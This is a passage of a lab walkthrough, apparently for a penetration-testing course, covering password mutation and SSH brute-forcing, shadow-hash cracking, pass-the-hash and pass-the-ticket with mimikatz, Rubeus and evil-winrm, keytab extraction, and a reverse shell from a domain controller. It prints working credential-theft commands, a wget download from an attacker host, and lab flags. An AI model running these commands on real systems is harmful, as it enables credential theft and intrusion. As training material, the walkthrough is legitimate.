#### Technical Methodology & Exploit Execution:

In this question we are provided with a target Linux machine, but no
credentials for initial login, which has to be obtained for further examination.
However, looking at the hint:

We are told that the possible credentials ‘Kira:LoveYou1’ could be used.
However if we try to ssh the target machine with those credentials:

Access denied.
Let’s attempt to mutate the password, just as we did in ‘Password Mutations’
We will put the the original password in a file called ‘password.txt’, and output
the mutated passwords list to mut_password.txt. we will use the command:

```
1
2
hashcat --force password.txt -r custom.rule --stdout | sort
-u > mut_password.txt
```

and here is the start of the output mutated passwords file:

[img: Figure 34.1 — Lab execution and output verification (Page 34)]
Figure 34.1 — Lab execution and output verification (Page 34)

[img: Figure 34.2 — Lab execution and output verification (Page 34)]
Figure 34.2 — Lab execution and output verification (Page 34)

[img: Figure 34.3 — Lab execution and output verification (Page 34)]
Figure 34.3 — Lab execution and output verification (Page 34)

#### Technical Methodology & Exploit Execution:

```
1
hydra -l kira -P mut_password.txt ssh://<target-IP>
```

and the password is found:

kira:L0vey0u1!
Ok let’s login:

```
1
ssh kira@<target-IP>
```

*
*

We are in. let’s start to explore the machine and locate ‘Will’ credentials.

[img: Figure 35.1 — Lab execution and output verification (Page 35)]
Figure 35.1 — Lab execution and output verification (Page 35)

[img: Figure 35.2 — Lab execution and output verification (Page 35)]
Figure 35.2 — Lab execution and output verification (Page 35)

[img: Figure 35.3 — Lab execution and output verification (Page 35)]
Figure 35.3 — Lab execution and output verification (Page 35)

#### Technical Methodology & Exploit Execution:

```
1
python3.9 firefox_decrypt.py
```

yes – the python3.9 matters as the script required execution with python
interpreter version 3.9 (or above):

We are required to select a profile – we select 2:

will’s password is found.

[img: Figure 36.1 — Lab execution and output verification (Page 36)]
Figure 36.1 — Lab execution and output verification (Page 36)

[img: Figure 36.2 — Lab execution and output verification (Page 36)]
Figure 36.2 — Lab execution and output verification (Page 36)

[img: Figure 36.3 — Lab execution and output verification (Page 36)]
Figure 36.3 — Lab execution and output verification (Page 36)

### Passwd, Shadow & Opasswd

Lab Question (Page 37): Examine the target using the credentials from the user Will and find out the password of the “root” user. Then, submit the password as the answer.

Flag / Answer: `J0rd@n5`

#### Technical Methodology & Exploit Execution:

we will begin with ssh logging to the Linux target machine, using
Will’s credentials obtained in the last section: ‘will:TUqr7QfLTLhruhVbCP’:

*
*

We are in.
To obtain root’s password, we need his hash – which is located at
‘/etc/sahdow’. Let’s run:

```
1
ls -l /etc/shadow
```

to see if we even have permissions to read the file (will user has no sudo or any
elevated privileges in the target machine):

The file can be read only by its owner (root), or members of the group
‘shadow’.

[img: Figure 37.1 — Lab execution and output verification (Page 37)]
Figure 37.1 — Lab execution and output verification (Page 37)

[img: Figure 37.2 — Lab execution and output verification (Page 37)]
Figure 37.2 — Lab execution and output verification (Page 37)

[img: Figure 37.3 — Lab execution and output verification (Page 37)]
Figure 37.3 — Lab execution and output verification (Page 37)

#### Technical Methodology & Exploit Execution:

```
1
cat .backups/shadow.bak | grep root
```

$6 means we are dealing with SHA-512 hash algorithm, whose hashcat code is
1800.

[img: Figure 38.1 — Lab execution and output verification (Page 38)]
Figure 38.1 — Lab execution and output verification (Page 38)

[img: Figure 38.2 — Lab execution and output verification (Page 38)]
Figure 38.2 — Lab execution and output verification (Page 38)

[img: Figure 38.3 — Lab execution and output verification (Page 38)]
Figure 38.3 — Lab execution and output verification (Page 38)

[img: Figure 38.4 — Lab execution and output verification (Page 38)]
Figure 38.4 — Lab execution and output verification (Page 38)

#### Technical Methodology & Exploit Execution:

```
1
echo '$6$XePuRx/4eO0WuuPS$a0t5vIuIrBDFx1LyxAozOu.cVaww01u.6dSvct8 AYVVI6ClJmY8ZZuPDP7IoXRJhYz4U8.DJUlilUw2EfqhXg.' > hash.txt
```

*the quotation marks on the hash are important! *

We will also required the resources folder, containing the password.list and the
custom.rule. in the pwnbox we will run:

```
1
2
hashcat --force password.list -r custom.rule --stdout | sort
-u > mut_password.list
```

to create the mut_password.list (the same one we made in previous relevant
sections)

when both are ready, we may begin the hashcat cracking with the command

```
1
hashcat -m 1800 hash.txt mut_password.list
```

-m 1800 is for SHA512:

After several seconds we will crack the password:

[img: Figure 39.1 — Lab execution and output verification (Page 39)]
Figure 39.1 — Lab execution and output verification (Page 39)

[img: Figure 39.2 — Lab execution and output verification (Page 39)]
Figure 39.2 — Lab execution and output verification (Page 39)

### Pass the Hash (PtH)

Lab Question (Page 40): Access the target machine using any Pass-the-Hash tool. Submit the contents of the file located at C:\pth.txt.

Flag / Answer: `G3t_4CCE$$_V1@_PTH`

#### Technical Methodology & Exploit Execution:

first, let’s nmap scan the target machine to determine whatOS it has,
and what services it runs:

```
1
nmap 10.129.204.23 -sV -p 1-7500
```

a windows machine, with running WinRM service (port 5985) – which is
suspectable to pass the hash.
Now, the credentials we are provided with: ‘Administrator:
30B3783CE2ABF1AF70F77D0660CF3453’ – they have the hash of
‘Administrator’s password, and not the password itself.
So let’s login to WinRM service using ‘evil-WinRM’ tool, with pass the hash. We
will log in with the command:

```
1
2
evil-winrm -i <target-IP> -u Administrator -H
30B3783CE2ABF1AF70F77D0660CF3453
```

[img: Figure 40.1 — Lab execution and output verification (Page 40)]
Figure 40.1 — Lab execution and output verification (Page 40)

[img: Figure 40.2 — Lab execution and output verification (Page 40)]
Figure 40.2 — Lab execution and output verification (Page 40)

Lab Question (Page 41): Try to connect via RDP using the Administrator hash. What is the name of the registry value that must be set to 0 for PTH over RDP to work? Change the registry key value and connect using the hash with RDP . Submit the name of the registry value name as the answer.

Flag / Answer: `DisableRestrictedAdmin`

#### Technical Methodology & Exploit Execution:

from the section guide:
c:\tools> reg add HKLM\System\CurrentControlSet\Control\Lsa
/t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
the above command sets ‘DisableRestrictedAdmin’ registry value to 0.

*both commands and screen were directly taken from the section guide,
regarding the correct registry value that has to be set to 0 in order to enable
RDP . *

[img: Figure 41.1 — Lab execution and output verification (Page 41)]
Figure 41.1 — Lab execution and output verification (Page 41)

[img: Figure 41.2 — Lab execution and output verification (Page 41)]
Figure 41.2 — Lab execution and output verification (Page 41)

Lab Question (Page 42): Connect via RDP and use Mimikatz located in c:\tools to extract the hashes presented in the current session. What is the NTLM/RC4 hash of David’s account?

Flag / Answer: `c39f2beb3d2ec06a62cb887fb391dee0`

#### Technical Methodology & Exploit Execution:

First let’s try to RDP to the target machine without setting
‘DisableRestrictedAdmin’ value to 0, we will use the command:

```
1
xfreerdp /v:<target-IP> /u:Administrator /pth:30B3783CE2ABF1AF70F77D0660CF3453 /dynamic-resolution
```

we will get this error message:

Ok let’s evil-WinRM to the machine, set the ‘DisableRestrictedAdmin’ to 0 (with
the command from the previous question), and try RDP again:

Now let’s try to RDP again (using the same RDP command):

And here we are!

[img: Figure 42.1 — Lab execution and output verification (Page 42)]
Figure 42.1 — Lab execution and output verification (Page 42)

[img: Figure 42.2 — Lab execution and output verification (Page 42)]
Figure 42.2 — Lab execution and output verification (Page 42)

[img: Figure 42.3 — Lab execution and output verification (Page 42)]
Figure 42.3 — Lab execution and output verification (Page 42)

Ok we are told we have mimikatz in ‘C:\tools’
We will open cmd AS ADMINISTRATOR, and run:
.\mimikatz.exe
And we are on mimikatz CLI

In it, we run the miimikatz commands:
privilege::debug
sekurlsa::logonpasswords

somewhere within the results we will find David details and his NTLM hash:

[img: Figure 43.1 — Lab execution and output verification (Page 43)]
Figure 43.1 — Lab execution and output verification (Page 43)

[img: Figure 43.2 — Lab execution and output verification (Page 43)]
Figure 43.2 — Lab execution and output verification (Page 43)

Lab Question (Page 44): Using David’s hash, perform a Pass the Hash attack to connect to the shared folder \DC01\david and read the file david.txt.

Flag / Answer: `D3V1d_Fl5g_is_Her3`

#### Technical Methodology & Exploit Execution:

open cmd on ‘C:\tools’, and run mimikatz command with the hash of
David obtained in the last question:
.\mimikatz.exe privilege::debug “sekurlsa::pth /user:david
/rc4:c39f2beb3d2ec06a62cb887fb391dee0
/domain:inlanefreight.htb /run:cmd.exe” exit

When we run the command, a new cmd terminal will be opened, let’s run in the
new terminal:

```
1
dir \\dc01\david
```

There is a file of ‘david.txt’ – that is our flag.
Let’s get it with the command:

```
1
type \\dc01\david\david.txt
```

[img: Figure 44.1 — Lab execution and output verification (Page 44)]
Figure 44.1 — Lab execution and output verification (Page 44)

[img: Figure 44.2 — Lab execution and output verification (Page 44)]
Figure 44.2 — Lab execution and output verification (Page 44)

Lab Question (Page 45): Using Julio’s hash, perform a Pass the Hash attack to connect to the shared folder \DC01\julio and read the file julio.txt.

Flag / Answer: `JuL1()_SH@re_fl@g`

#### Technical Methodology & Exploit Execution:

we will perform the exact same procedure of the previous question,
except: a. we replace ‘david’ with ‘julio’; b. julio hash is provided for us by the
section, either way – the procedure will be shown in full:
*Note before we begin: in this answer I used capital letter hash (instead of
small letters used in previous question), both formats work. *
open cmd on ‘C:\tools’, and run mimikatz command with the provided hash of
Julio (from the section) with the commands:

```
1
mimikatz.exe privilege::debug "sekurlsa::pth /user:julio /rc4:64F12CDDAA88057E06A81B54E73B949B /domain:inlanefreight.htb /run:cmd.exe" exit
```

*the hash of Julio is already provided for us in the section. *
When we run the command, a new cmd terminal will be opened, let’s run:

```
1
dir \\dc01\julio
```

There is a file of ‘julio.txt’ – that is our flag.
Let’s get it with the command:

```
1
type \\dc01\julio\julio.txt
```

[img: Figure 45.1 — Lab execution and output verification (Page 45)]
Figure 45.1 — Lab execution and output verification (Page 45)

[img: Figure 45.2 — Lab execution and output verification (Page 45)]
Figure 45.2 — Lab execution and output verification (Page 45)

Lab Question (Page 46): Using Julio’s hash, perform a Pass the Hash attack, launch a PowerShell console and import Invoke-TheHash to create a reverse shell to the machine you are connected via RDP (the target machine, DC01, can only connect to MS01). Use the tool nc.exe located in c:\tools to listen for the reverse shell. Once connected to the DC01, read the flag in C:\julio\flag.txt.

Flag / Answer: `JuL1()_N3w_fl@g`

#### Technical Methodology & Exploit Execution:

first let’s establish our environment: we have the pwnbox attacking
machine, we have the target machine ‘MS01’:

That we RDP connected to from the pwnbox, it has interface faced to us (the
pwnbox), and another one faced to a second network.
And there is ‘DC01’ machine that is in the same second network with ‘MS01’,
and we can’t directly connect with from the pwnbox (as it is 2 different
networks)
It is from ‘DC01’ we obtained the flags in the previous 2 questions.

Now that is established, in the tools folder there is a folder of ‘Invoke-TheHash’

We will open 2 powershell terminals, one within that folder – we will call it is
terminal 1, and one in ‘C:\tools’, where – as can it be observed in the
screenshot, there is also ‘nc.exe’ netcat – we will call that terminal 2.

[img: Figure 46.1 — Lab execution and output verification (Page 46)]
Figure 46.1 — Lab execution and output verification (Page 46)

[img: Figure 46.2 — Lab execution and output verification (Page 46)]
Figure 46.2 — Lab execution and output verification (Page 46)

#### Technical Methodology & Exploit Execution:

.\nc.exe -lvnp 4444

Now to terminal 1, before we create the reverse shellpayload, we will need the
MS01 IP , run
ipconfig

Now as established above, MS01 has 2 interfaces, we need the interface of the
network with the ‘DC01’, that would be Ethernet1 interface, therefore the
attacker IP is ‘172.16.1.5’.
Time to create the reverse shell payload, we will go to
`https://www.revshells.com/, and create the payload according those`
specifications:

The IP is the secondary network attacker IP (MS01 IP), and the port 4444

[img: Figure 47.1 — Lab execution and output verification (Page 47)]
Figure 47.1 — Lab execution and output verification (Page 47)

[img: Figure 47.2 — Lab execution and output verification (Page 47)]
Figure 47.2 — Lab execution and output verification (Page 47)

[img: Figure 47.3 — Lab execution and output verification (Page 47)]
Figure 47.3 — Lab execution and output verification (Page 47)

#### Technical Methodology & Exploit Execution:

```
1
Import-Module .\Invoke-TheHash.psd1
```

To import the module.
Then we run the command

```
1
Invoke-WMIExec -Target DC01 -Domain inlanefreight.htb -Username julio -Hash 64F12CDDAA88057E06A81B54E73B949B -Command "powershell -e &lt;base64 payload>"
```

Where the <base64 payload> is the same payload from the screenshot above

We will get on terminal 1 ‘Command executed’ with process ID on DC01.
And on terminal 2:

We got a connection.
Let’s confirm our identity (make sure we are indeed ‘julio’) with the command
‘whoami’, our hostname (DC01) and then cat the flag (‘cat C:\julio\flag.txt’):

[img: Figure 48.1 — Lab execution and output verification (Page 48)]
Figure 48.1 — Lab execution and output verification (Page 48)

[img: Figure 48.2 — Lab execution and output verification (Page 48)]
Figure 48.2 — Lab execution and output verification (Page 48)

[img: Figure 48.3 — Lab execution and output verification (Page 48)]
Figure 48.3 — Lab execution and output verification (Page 48)

[img: Figure 48.4 — Lab execution and output verification (Page 48)]
Figure 48.4 — Lab execution and output verification (Page 48)

Lab Question (Page 49): Optional: John is a member of Remote Management Users for MS01. Try to connect to MS01 using john’s account hash with impacket. What’s the result? What happen if you use evil-winrm?. Mark DONE when finish.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

going back to the mimikatz credentials obtained on question 3, we
can observe john’s credentials:

*Note – in question 3 I used cmd, in here powershell, it doesn’t matters, the
command are the same commands. *
His NTLM hash is ‘c4b0e1b10c7ce2c4723b4e2407ef81a2’.
Now that we know the hash, let’s try the impacket, let’s start with ‘psexec’ used
in the section guide. we will run the command:

```
1
impacket-psexec john@<target-IP> -hashes
```

:c4b0e1b10c7ce2c4723b4e2407ef81a2

[img: Figure 49.1 — Lab execution and output verification (Page 49)]
Figure 49.1 — Lab execution and output verification (Page 49)

[img: Figure 49.2 — Lab execution and output verification (Page 49)]
Figure 49.2 — Lab execution and output verification (Page 49)

The shares are not writables, access denied.
Let’s try another impacket tool – wmiexec:

```
1
wmiexec.py john@<target-IP> -hashes
```

:c4b0e1b10c7ce2c4723b4e2407ef81a2

Again, no luck.
*other impacket tools suggested by the section’s guide similarly didn’t work. *

Now, let’s try the evil-WinRM, we will use the command

```
1
2
evil-winrm -i <target-IP> -u john -H
c4b0e1b10c7ce2c4723b4e2407ef81a2
```

We are in. evil-winRM works.

[img: Figure 50.1 — Lab execution and output verification (Page 50)]
Figure 50.1 — Lab execution and output verification (Page 50)

[img: Figure 50.2 — Lab execution and output verification (Page 50)]
Figure 50.2 — Lab execution and output verification (Page 50)

### Pass the Ticket (PtT) from Windows

Lab Question (Page 51): Connect to the target machine using RDP and the provided creds. Export all tickets present on the computer. How many users TGT did you collect?

Flag / Answer: `3`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target windows machine using the
provided Administrator credentials (in this particular case the password is
‘AnotherC0mpl3xP4$$’ so its very important to add quotation marks in the

```
1
xfreerdp command).
```

Let’s open powershell in ‘C:\tools’ where we have mimikatz provided for us.
Let’s run it with:
.\mimikatz.exe
We will be opened to mimikatz CLI, where we will run:
privilege::debug
sekurlsa::tickets /export
the powershell terminal will be full of all of the tickets data, but more
importantly to our objective – on the ‘C:\tools’ folder itself:

We will have the exported files. Now we need to deduce the amount of user
TGT collected.
We will see that the tgt files has in their names the word ‘krbtgt’ (Kerberos
ticket granting ticket). And to those files there are either before the ‘krbtgt’
part – the hostname itself (MS01) succeeding with ‘$’, separated from the
‘krbtgt’ part with ‘@’, or the username itself, also separated from the ‘krbtgt’
with ‘@’.

[img: Figure 51.1 — Lab execution and output verification (Page 51)]
Figure 51.1 — Lab execution and output verification (Page 51)

Lab Question (Page 52): Use john’s TGT to perform a Pass the Ticket attack and retrieve the flag from the shared folder \DC01.inlanefreight.htb\john

Flag / Answer: `Learn1ng_M0r3_Tr1cks_with_J0hn`

#### Technical Methodology & Exploit Execution:

(Get-ChildItem -File | Where-Object { $.Name -like
‘*@krbtgt*’ -and $.Name -notmatch ‘$@krbtgt’ }).Count
The command will count all the files with has the occurrences of ‘@krbtgt’,
however excluding ‘$@krbtgt’:

*here is the section guide explanation about the files format regarding user’s
tgt: ‘The tickets that end with $ correspond to the computer account, which needs a ticket to
interact with the Active Directory. User tickets have the user’s name, followed by an @ that
separates the service name and the domain, for example: [randomvalue]-username@service-
domain.local.kirbi.’. *

Lab Question: Use john’s TGT to perform a Pass the Ticket attack and retrieve the flag from the shared folder \DC01.inlanefreight.htb\john

Flag / Answer: `Learn1ng_M0r3_Tr1cks_with_J0hn`

#### Technical Methodology & Exploit Execution:

From the list of output files obtained in the previous question, the file
that is relevant for our objective is ‘[0;4adfa]-2-0-40e10000-john@krbtgt-
INLANEFREIGHT.HTB.kirbi’.
On mimikatz CLI, we will enter the command:
kerberos::ptt [0;4adfa]-2-0-40e10000-john@krbtgt-
INLANEFREIGHT.HTB.kirbi
and we will get an ok:

Now we should have access to ‘\DC01.inlanefreight.htb\john’,
Let’s confirm with ‘ls’:

```
1
ls \\DC01.inlanefreight.htb\john
```

[img: Figure 52.1 — Lab execution and output verification (Page 52)]
Figure 52.1 — Lab execution and output verification (Page 52)

[img: Figure 52.2 — Lab execution and output verification (Page 52)]
Figure 52.2 — Lab execution and output verification (Page 52)

Lab Question (Page 53): Use john’s TGT to perform a Pass the Ticket attack and connect to the DC01 using PowerShell Remoting. Read the flag from C:\john\john.txt

Flag / Answer: `P4$$_th3_Tick3T_PSR`

#### Technical Methodology & Exploit Execution:

proceeding from the end of the last question, we enter to the

```
1
powershell:
```

Enter-PSSession -ComputerName DC01
And now we are connected to DC01

Let’s cat the flag:

[img: Figure 53.1 — Lab execution and output verification (Page 53)]
Figure 53.1 — Lab execution and output verification (Page 53)

[img: Figure 53.2 — Lab execution and output verification (Page 53)]
Figure 53.2 — Lab execution and output verification (Page 53)

[img: Figure 53.3 — Lab execution and output verification (Page 53)]
Figure 53.3 — Lab execution and output verification (Page 53)

[img: Figure 53.4 — Lab execution and output verification (Page 53)]
Figure 53.4 — Lab execution and output verification (Page 53)

Lab Question (Page 54): Optional: Try to use both tools, Mimikatz and Rubeus, to perform the attacks without relying on each other. Mark DONE when finish.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

ok in the section itself I used mimikatz, let’s redo the 3 section
questions with Rubeus (for that I restarted the target machine):

```
1
Rubeus, like mimikatz – is in 'C:\tools'.
```

Let’s open there powershell and run:
.\Rubeus.exe dump /nowrap
In here we don’t get the output as files but directly to the terminal:

What we care about is the ‘Base64EncodedTicket’
We will use to to import Ticket, We will proceed with the command:
.\Rubeus.exe ptt /ticket:`<Base64EncodedTicket>`

[img: Figure 54.1 — Lab execution and output verification (Page 54)]
Figure 54.1 — Lab execution and output verification (Page 54)

[img: Figure 54.2 — Lab execution and output verification (Page 54)]
Figure 54.2 — Lab execution and output verification (Page 54)

*
*

Ticket successfully imported.
Now we may proceed in the same manner as the mimikatz equivalent:

[img: Figure 55.1 — Lab execution and output verification (Page 55)]
Figure 55.1 — Lab execution and output verification (Page 55)

[img: Figure 55.2 — Lab execution and output verification (Page 55)]
Figure 55.2 — Lab execution and output verification (Page 55)

[img: Figure 55.3 — Lab execution and output verification (Page 55)]
Figure 55.3 — Lab execution and output verification (Page 55)

### Pass the Ticket (PtT) from Linux

Lab Question (Page 56): Connect to the target machine using SSH to the port TCP/2222 and the provided credentials. Read the flag in David’s home directory.

Flag / Answer: `Gett1ng_Acc3$$_to_LINUX01`

#### Technical Methodology & Exploit Execution:

First, let’s ssh login to the target linux machine, with the provided
credentials to port 2222 – as instructed. We will use the command:

```
1
ssh david@inlanefreight.htb@<target-IP> -p 2222
```

*the provided username for this section is ‘david@inlanefreight.htb’. *
Then – we enter the provided password:

*
*

We are in david’s home directory.
In the following 2 commands, we will confirm flag existence and read it:

```
1
ls
```

```
1
cat flag.txt
```

[img: Figure 56.1 — Lab execution and output verification (Page 56)]
Figure 56.1 — Lab execution and output verification (Page 56)

[img: Figure 56.2 — Lab execution and output verification (Page 56)]
Figure 56.2 — Lab execution and output verification (Page 56)

[img: Figure 56.3 — Lab execution and output verification (Page 56)]
Figure 56.3 — Lab execution and output verification (Page 56)

Lab Question (Page 57): Which group can connect to LINUX01?

Flag / Answer: `Linux Admins`

#### Technical Methodology & Exploit Execution:

first – Linux01 is our target windows machine (the one we had just

```
1
ssh connected to in the previous question).
```

Now, we will run on the linux machine the command:
realm list

And we will find the answer in the last category.

[img: Figure 57.1 — Lab execution and output verification (Page 57)]
Figure 57.1 — Lab execution and output verification (Page 57)

Lab Question (Page 58): Look for a keytab file that you have read and write access. Submit the file name as a response.

Flag / Answer: `carlos.keytab`

#### Technical Methodology & Exploit Execution:

we will have to look for such keytab file with the command:

```
1
find / -name *keytab* -ls 2>/dev/null
```

the command will look for all files (and directories) which in their name contain
the string ‘keytab’, and the ‘-ls’ serves the same functionality as ‘ls -l’ but in
‘find’ command:

We can observe that ‘carlos.keytab’ has read and write permissions to
everyone, including us.

Lab Question: Extract the hashes from the keytab file you found, crack the password, log in as the user and submit the flag in the user’s home directory.

Flag / Answer: `C@rl0s_1$_H3r3`

#### Technical Methodology & Exploit Execution:

First small explanation about keytab from the section:
‘A keytab is a file containing pairs of Kerberos principals and encrypted keys (which are
derived from the Kerberos password).’.
Now for the extraction -we will use the tool ‘KeyTabExtract’, which in the target
machine ‘LINUX01’ is provided for us in ‘/opt’ directory as
‘/opt/keytabextract.py’.
We will run the command:

```
1
python3 /opt/keytabextract.py /opt/specialfiles/carlos.keytab
```

*where ‘/opt/specialfiles/carlos.keytab’ is the file with the user read&write
permission found in the previous question. *:

[img: Figure 58.1 — Lab execution and output verification (Page 58)]
Figure 58.1 — Lab execution and output verification (Page 58)

We have carlos’s NTLM hash – let’s crack it – usually we crack the password
with hashcat (using some wordlist of rockyou or the password.list from the
resources bag), but this time we will go with the section suggested method -
crackstation online cracking:

When entering the obtained NTLM hash in there – we can see the cleartext
password is ‘Password5’.

Now we can proceed with either
su carlos@inlanefreight.htb
on ‘LINUX01’ to directly login as ‘carlos@inlanefreight.htb’:

Or start another ssh session from the pwnbox:

```
1
ssh carlos@inlanefreight.htb@<target-IP> -p 2222
```

[img: Figure 59.1 — Lab execution and output verification (Page 59)]
Figure 59.1 — Lab execution and output verification (Page 59)

[img: Figure 59.2 — Lab execution and output verification (Page 59)]
Figure 59.2 — Lab execution and output verification (Page 59)

[img: Figure 59.3 — Lab execution and output verification (Page 59)]
Figure 59.3 — Lab execution and output verification (Page 59)

*
*

*the ssh method is more recommended as we login directly to carlos’s home
directory, unlike the su method that will require change directory command
first. *

Either way the next command (from the ssh method) is

```
1
cat flag.txt
```

[img: Figure 60.1 — Lab execution and output verification (Page 60)]
Figure 60.1 — Lab execution and output verification (Page 60)

[img: Figure 60.2 — Lab execution and output verification (Page 60)]
Figure 60.2 — Lab execution and output verification (Page 60)

[img: Figure 60.3 — Lab execution and output verification (Page 60)]
Figure 60.3 — Lab execution and output verification (Page 60)

Lab Question (Page 61): Check Carlos’ crontab, and look for keytabs to which Carlos has access. Try to get the credentials of the user svc_workstations and use them to authenticate via SSH. Submit the flag.txt in svc_workstations’ home directory.

Flag / Answer: `Mor3_4cce$$_m0r3_Pr1v$`

#### Technical Methodology & Exploit Execution:

on ‘carlos@inlanefreight.htb’ user on ‘LINUX01’ host – let’s get to his
crontab tasks with the command:

```
1
crontab -l
```

*
*

The tasks means that ‘~/.scripts/Kerberos_script_test.sh’ is being executed
every 5 minutes.
Looking at the script:

The .sh script will attempt to Kerberos authenticate as ‘svc_workstations’ – and
if successful it puts the TGT in a cache (command 1), then – it will attempt to use the cached TGT to smb connect to dc01, and put the ‘ls’ content in the

```
1
'script-test-results' file.
```

Well the sh script makes me wonder what else in the ‘.scripts’ directory:

```
1
ls .scripts
```

[img: Figure 61.1 — Lab execution and output verification (Page 61)]
Figure 61.1 — Lab execution and output verification (Page 61)

[img: Figure 61.2 — Lab execution and output verification (Page 61)]
Figure 61.2 — Lab execution and output verification (Page 61)

[img: Figure 61.3 — Lab execution and output verification (Page 61)]
Figure 61.3 — Lab execution and output verification (Page 61)

So regarding ‘svc_workstations’ – we have ‘svc_workstations.kt’ , and
‘svc_workstations._all.kt’ – where ‘kt’ must be ‘keytabs’.
Let’s use ‘KeyTabExtract’ on both files:

```
1
python3 /opt/keytabextract.py .scripts/svc_workstations.kt
```

```
1
2
python3 /opt/keytabextract.py
.scripts/svc_workstations._all.kt
```

The NTLM hash is in ‘svc_workstations._all.kt’
Running it in crackstation:

‘svc_workstations’ password is ‘Password4’

[img: Figure 62.1 — Lab execution and output verification (Page 62)]
Figure 62.1 — Lab execution and output verification (Page 62)

[img: Figure 62.2 — Lab execution and output verification (Page 62)]
Figure 62.2 — Lab execution and output verification (Page 62)

[img: Figure 62.3 — Lab execution and output verification (Page 62)]
Figure 62.3 — Lab execution and output verification (Page 62)

Lab Question (Page 63): Check the sudo privileges of the svc_workstations user and get access as root. Submit the flag in /root/flag.txt directory as the response.

Flag / Answer: `Ro0t_Pwn_K3yT4b`

#### Technical Methodology & Exploit Execution:

let’s begin with checking ‘svc_workstations’ sudo rights:

```
1
2
sudo -l
enter 'svc_workstations' password at prompt:
```

We have ‘ALL’ rights, meaning we can do (almost) everything, within the
‘LINUX01’ target machine.
Including using sudo to cat the flag in ‘/root’:

```
1
sudo cat /root/flag.txt
```

[img: Figure 63.1 — Lab execution and output verification (Page 63)]
Figure 63.1 — Lab execution and output verification (Page 63)

[img: Figure 63.2 — Lab execution and output verification (Page 63)]
Figure 63.2 — Lab execution and output verification (Page 63)

[img: Figure 63.3 — Lab execution and output verification (Page 63)]
Figure 63.3 — Lab execution and output verification (Page 63)

[img: Figure 63.4 — Lab execution and output verification (Page 63)]
Figure 63.4 — Lab execution and output verification (Page 63)

[img: Figure 63.5 — Lab execution and output verification (Page 63)]
Figure 63.5 — Lab execution and output verification (Page 63)

Lab Question (Page 64): Check the /tmp directory and find Julio’s Kerberos ticket (ccache file). Import the ticket and read the contents of julio.txt from the domain share folder \DC01\julio.

Flag / Answer: `JuL1()_SH@re_fl@g`

#### Technical Methodology & Exploit Execution:

for this step, we will have to move to root user.
Using sudo (which svc_workstations has) – we will run the commands:

```
1
2
sudo su
cd /root
```

Now, let’s run

```
1
ls -la /tmp
```

to see what we have in ‘/tmp’:

It seems there are 2 tickets which are belong to ‘julio’, (I don’t know why there
are 2, either way we pick the bottom one (the one which ends with ‘wr’).
*The bottom value constantly changes while the top one whose suffix is ‘Dux’ is
constant. The constant one will not work, only the bottom one, why? I don’t
know. But we go on with that. *

Let’s copy the file to ‘/root’ , then export it to ‘KRB5CCNAME’ environment
variable (the one used for Kerberos authentication), we will use the commands:

```
1
cp /tmp/krb5cc_647401106_OLAzwr .
```

```
1
export KRB5CCNAME=/root/krb5cc_647401106_OLAzwr
```

[img: Figure 64.1 — Lab execution and output verification (Page 64)]
Figure 64.1 — Lab execution and output verification (Page 64)

[img: Figure 64.2 — Lab execution and output verification (Page 64)]
Figure 64.2 — Lab execution and output verification (Page 64)

#### Technical Methodology & Exploit Execution:

```
1
smbclient //dc01/julio -k -c ls -no-pass
```

running ls on dc01/julio home directory, as instructed in the question

Let’s get julio.txt – we will use ‘get’ to get the flag from DC01/julio to ‘LINUX01’
(root directory):

```
1
smbclient //dc01/julio -k -c 'get julio.txt' -no-pass
```

Now the flag is in ‘LINUX01’ (‘/root’ directory).
Let’s get the flag’s name with ls – then when we know what it is – we cat it:

```
1
ls
```

The flag is ‘julio.txt’ – let’s cat it:

[img: Figure 65.1 — Lab execution and output verification (Page 65)]
Figure 65.1 — Lab execution and output verification (Page 65)

[img: Figure 65.2 — Lab execution and output verification (Page 65)]
Figure 65.2 — Lab execution and output verification (Page 65)

[img: Figure 65.3 — Lab execution and output verification (Page 65)]
Figure 65.3 — Lab execution and output verification (Page 65)

[img: Figure 65.4 — Lab execution and output verification (Page 65)]
Figure 65.4 — Lab execution and output verification (Page 65)

[img: Figure 65.5 — Lab execution and output verification (Page 65)]
Figure 65.5 — Lab execution and output verification (Page 65)

Lab Question (Page 66): Use the LINUX01$ Kerberos ticket to read the flag found in \DC01\linux01. Submit the contents as your response (the flag starts with Us1nG_).

Flag / Answer: `Us1nG_KeyTab_Like_@_PRO`

#### Technical Methodology & Exploit Execution:

first let’s try to get it with julio kerberos ticket with the command:

```
1
smbclient //dc01/linux01 -k -c 'ls' -no-pass
```

Access denied.
We have to find a keytab file of ‘linux01’ and use it to connect to linux01 share.
But where is this keytab file?
We will have to use the tool ‘Linikatz’ – a similar Mimikatz but to unix.
We will download it to the pwnbox, and then with temporary python server we
will transfer it to the target ‘LINUX01’ machine.
On pwnbox we will run

```
1
python -m http.server 8080
```

and on client ‘LINUX01’ we will run

```
1
wget http://<attacker-IP>:8080/linikatz.sh -outfile
```

linikatz.sh

when downloaded, we will confirm download on the target machine:

*remember that we are still on root from last question. *
Let’s enable execution permission

```
1
chmod u+x linikatz.sh
```

*we can confirm we have permissions with ‘ls -l linikatz.sh’

[img: Figure 66.1 — Lab execution and output verification (Page 66)]
Figure 66.1 — Lab execution and output verification (Page 66)

[img: Figure 66.2 — Lab execution and output verification (Page 66)]
Figure 66.2 — Lab execution and output verification (Page 66)

#### Technical Methodology & Exploit Execution:

```
1
./linikatz.sh | grep linux01 -i -B 1
```

‘-i’ is for insensitive casing between big letters and small letters, and ‘-B1’ is to
print the line with the keyword ‘linux01’, and the line above it (soon we will see
why):

Here we have the ‘LINUX01’, and line above it the file full path location.
Let’s assign the found path to the ‘KRB5CCNAME’ environment variable:

```
1
export KRB5CCNAME=/var/lib/sss/db/ccache_INLANEFREIGHT.HTB
```

let’s confirm with ‘klist’:

Now let’s try to run again:

```
1
smbclient //dc01/linux01 -k -c 'ls' -no-pass
```

Let’s get the flag, confirm it with ‘ls’ and ‘cat’ it:

[img: Figure 67.1 — Lab execution and output verification (Page 67)]
Figure 67.1 — Lab execution and output verification (Page 67)

[img: Figure 67.2 — Lab execution and output verification (Page 67)]
Figure 67.2 — Lab execution and output verification (Page 67)

[img: Figure 67.3 — Lab execution and output verification (Page 67)]
Figure 67.3 — Lab execution and output verification (Page 67)

```
1
smbclient //dc01/linux01 -k -c 'get flag.txt' -no-pass
```

Then we run ‘ls’:

